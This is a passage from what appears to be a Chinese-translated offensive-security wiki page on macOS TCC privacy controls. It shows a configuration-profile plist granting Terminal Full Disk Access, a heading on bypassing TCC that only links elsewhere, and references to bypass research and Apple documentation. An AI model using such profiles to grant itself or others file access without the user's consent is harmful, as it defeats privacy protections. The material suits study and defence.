<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>绕过 TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [深入解析 macOS TCC.db - Rainforest QA 博客](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - 跟踪 com.apple.macl 的脚本（brunerd 的 Gist）](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [跟踪并处理 com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [无意与蓄意绕过 macOS TCC 用户隐私保护](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [更改主目录并绕过 TCC（又称 CVE-2020-27937）](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [TCC 中的 SQL 注入：以及它（可能）为何不构成安全风险（这一次）](https://wts.dev/posts/tcc-sql-injection/)
- [7] [macOS 上 TCC.db 的位置与获取方式](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [配置 macOS 应用沙盒](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [相机授权](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Apple 设备的“隐私偏好策略控制”设备管理负载设置](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [剖析一次 macOS 入侵：从诱骗到失陷](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
